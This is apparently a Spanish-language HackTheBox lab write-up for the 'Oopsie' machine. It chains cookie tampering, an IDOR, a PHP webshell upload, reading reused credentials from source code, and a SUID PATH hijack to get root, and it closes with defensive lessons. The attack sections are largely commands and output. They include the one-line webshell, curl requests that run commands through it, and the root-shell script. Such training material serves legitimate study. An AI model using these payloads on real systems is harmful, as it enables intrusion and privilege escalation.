---
tags: [htb, starting-point, tier2, writeup]
platform: HackTheBox
tier: Starting Point - Tier 2
maquina: Oopsie
os: Linux (Ubuntu)
dificultad: Very Easy
ip: 10.129.219.220
fecha: 2026-08-02
---

# Oopsie — HTB Starting Point (Tier 2)

## Resumen

Máquina Linux (Ubuntu) que expone SSH y HTTP. El sitio web "MegaCorp Automotive" tiene un login con una opción de **"Login as Guest"** que fija cookies de sesión (`role`, `user`) sin firmar ni validar en servidor. Manipulando la cookie `role=admin` se accede al panel de administración, y explotando un **IDOR** en el parámetro `id` de la sección de cuentas se descubre el Access ID numérico del usuario `admin`. Suplantando ese Access ID vía cookie se desbloquea la sección **Uploads**, que no valida la extensión de los ficheros subidos, permitiendo subir una webshell PHP y lograr **RCE** como `www-data`. Enumerando el código fuente se encuentran credenciales de base de datos reutilizadas en el sistema para el usuario `robert` (SSH). Finalmente, `robert` pertenece al grupo `bugtracker`, dueño de un binario **SUID root** (`/usr/bin/bugtracker`) que invoca `cat` sin ruta absoluta; un **PATH hijack** permite ejecutar código arbitrario como root.

---

## 1. Reconocimiento

```bash
nmap -Pn -p- --min-rate=1000 -T4 10.129.219.220
nmap -Pn -sV -sC -p22,80 10.129.219.220
```

| Puerto | Servicio | Versión |
|--------|----------|---------|
| 22/tcp | SSH | OpenSSH 7.6p1 (Ubuntu) |
| 80/tcp | HTTP | Apache 2.4.29 (Ubuntu) — título "Welcome" |

El host no responde a ICMP (`Pn` necesario). El puerto 80 aloja el sitio "MegaCorp Automotive".

---

## 2. Enumeración web

```bash
gobuster dir -u http://10.129.219.220/ -w common.txt -t 50
```

Se descubre la ruta de login en `/cdn-cgi/login/`, junto a un formulario POST y un enlace **"Login as Guest"**:

```html
<form class="login" action="/cdn-cgi/login/index.php" method="POST">
...
<a href="/cdn-cgi/login/?guest=true">Login as Guest</a>
```

---

## 3. Bypass de autenticación — Login como invitado + IDOR de cookies

Al usar el enlace de invitado, el servidor fija dos cookies sin protección ni firma:

```bash
curl -c cookies.txt "http://10.129.219.220/cdn-cgi/login/?guest=true" -i
```

```
Set-Cookie: user=2233
Set-Cookie: role=guest
Location: /cdn-cgi/login/admin.php
```

Cambiando manualmente `role=guest` → `role=admin` se desbloquean las secciones de administración (Accounts, Branding, Clients, Uploads) del panel `admin.php`, aunque la sección **Uploads** sigue negando el acceso:

```
This action require super admin rights.
```

### IDOR en `admin.php?content=accounts&id=`

El parámetro `id` de la sección "Accounts" no valida pertenencia al usuario autenticado y permite enumerar otras cuentas por índice:

```bash
curl -b "role=admin; user=2233" "http://10.129.219.220/cdn-cgi/login/admin.php?content=accounts&id=1"
```

```
Access ID: 34322   Name: admin   Email: admin@megacorp.com
```

Se obtiene el **Access ID real del administrador (`34322`)**. Sustituyendo la cookie `user=2233` por `user=34322` (junto con `role=admin`) se suplanta la identidad del administrador y se desbloquea la sección **Uploads**:

```bash
curl -b "role=admin; user=34322" "http://10.129.219.220/cdn-cgi/login/admin.php?content=uploads"
```

```html
<form action="/cdn-cgi/login/admin.php?content=uploads&action=upload" method="POST" enctype="multipart/form-data">
<input type="file" name="fileToUpload"/>
```

---

## 4. Explotación — Unrestricted File Upload → RCE

El formulario de subida no valida la extensión del fichero (solo comprobación cosmética en frontend). Se sube una webshell PHP directamente:

```php
<?php system($_GET['cmd']); ?>
```

```bash
curl -b "role=admin; user=34322" \
  -F "name=test" -F "fileToUpload=@shell.php;type=image/jpeg" \
  "http://10.129.219.220/cdn-cgi/login/admin.php?content=uploads&action=upload"
```

```
The file shell.php has been uploaded.
```

El fichero queda accesible y se ejecuta como PHP en `/uploads/`:

```bash
curl "http://10.129.219.220/uploads/shell.php?cmd=id;hostname"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
oopsie
```

> Nota: el directorio `/uploads/` se limpia periódicamente (tarea programada), por lo que la webshell debe volver a subirse tras cada purga.

---

## 5. Post-explotación — Credenciales en código fuente

Búsqueda de ficheros PHP con lógica de conexión a base de datos:

```bash
curl -G --data-urlencode "cmd=cat /var/www/html/cdn-cgi/login/db.php" "http://10.129.219.220/uploads/shell.php"
```

```php
<?php
$conn = mysqli_connect('localhost','robert','M3g4C0rpUs3r!','garage');
?>
```

**Credenciales encontradas:** `robert` / `M3g4C0rpUs3r!`

Comprobación de usuarios del sistema:

```bash
curl -G --data-urlencode "cmd=cat /etc/passwd | grep -E 'sh$'" "http://.../shell.php"
```

```
root:x:0:0:root:/root:/bin/bash
robert:x:1000:1000:robert:/home/robert:/bin/bash
```

Las credenciales se reutilizan con éxito por SSH:

```bash
ssh robert@10.129.219.220
# password: M3g4C0rpUs3r!
```

```
robert@oopsie:~$ id
uid=1000(robert) gid=1000(robert) groups=1000(robert),1001(bugtracker)
robert@oopsie:~$ cat user.txt
[redactado]
```

---

## 6. Escalada de privilegios — SUID `bugtracker` + PATH Hijacking

`robert` pertenece al grupo `bugtracker`, dueño del binario:

```
-rwsr-xr-- 1 root bugtracker 8792 Jan 25  2020 /usr/bin/bugtracker
```

`sudo -l` confirma que `robert` **no** tiene privilegios sudo, por lo que la vía de escalada es el propio SUID.

Ejecutando el binario, este pide un "Bug ID" y muestra el contenido de un reporte:

```
------------------
: EV Bug Tracker :
------------------
Provide Bug ID:
1
---------------
Binary package hint: ev-engine-lib
...
```

Analizando los símbolos del binario:

```bash
strings /usr/bin/bugtracker | grep -iE "cat|system"
```

```
system
cat /root/reports/
```

El binario construye y ejecuta `system("cat /root/reports/" . $id)` **sin ruta absoluta** para `cat`, heredando el `PATH` del proceso que lo invoca. Al ser SUID root, esto permite un **PATH hijacking** clásico:

```bash
mkdir -p /tmp/x
cat > /tmp/x/cat << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 6777 /tmp/rootbash
EOF
chmod +x /tmp/x/cat

echo 1 | PATH=/tmp/x:$PATH /usr/bin/bugtracker
```

El `cat` malicioso se ejecuta con privilegios de root (heredados del SUID), copiando `/bin/bash` a `/tmp/rootbash` con bit SUID:

```
-rwsrwsrwx 1 root robert 1113504 /tmp/rootbash
```

```bash
/tmp/rootbash -p
```

```
id
uid=1000(robert) gid=1000(robert) euid=0(root) groups=1000(robert),1001(bugtracker)
cat /root/root.txt
[redactado]
```

---

## 7. Flags


Las flags no se publican: son la prueba de resolución de la máquina y compartirlas va contra las reglas de la plataforma.


## 8. Resumen de la cadena de ataque

1. Enumeración web → `/cdn-cgi/login/` con opción "Login as Guest"
2. Cookies `role`/`user` no firmadas → `role=guest` → `role=admin` (bypass de control de acceso)
3. IDOR en `admin.php?content=accounts&id=` → filtra Access ID real del admin (`34322`)
4. Suplantación de cookie `user=34322` → desbloqueo de sección "Uploads" (super admin)
5. Unrestricted File Upload (sin validación de extensión) → webshell PHP → RCE como `www-data`
6. Credenciales de MySQL en `db.php` (`robert:M3g4C0rpUs3r!`) reutilizadas para SSH
7. `robert` en grupo `bugtracker` → binario SUID root vulnerable a PATH hijacking (`cat` sin ruta absoluta)
8. Copia de `/bin/bash` con SUID vía PATH hijack → shell root

---

## 9. Lecciones / técnicas clave

- Los mecanismos de "login como invitado" que fijan cookies de sesión en texto plano (`role=guest`) sin firma ni validación server-side son triviales de manipular mediante Cookie IDOR.
- Un control de acceso "por rol" mal implementado (comparar solo el valor de una cookie) es equivalente a no tener control de acceso.
- Los IDOR en parámetros numéricos secuenciales (`id=1`, `id=2`...) permiten enumerar cuentas y filtrar identificadores internos usados después en otros controles de acceso (aquí, el Access ID reutilizado como cookie `user`).
- La validación de subida de ficheros debe hacerse siempre en servidor (extensión, tipo MIME real, contenido) — la comprobación solo en frontend no ofrece ninguna protección.
- La reutilización de credenciales entre la capa de aplicación (base de datos) y el sistema operativo (SSH) es un patrón recurrente que amplía el impacto de una fuga de código fuente.
- Un binario SUID que invoca comandos externos (`system()`, `popen()`, `exec()`) sin ruta absoluta es vulnerable a **PATH hijacking**: basta con anteponer un directorio controlado al `PATH` para que el binario ejecute un binario falso con los privilegios elevados del proceso SUID.
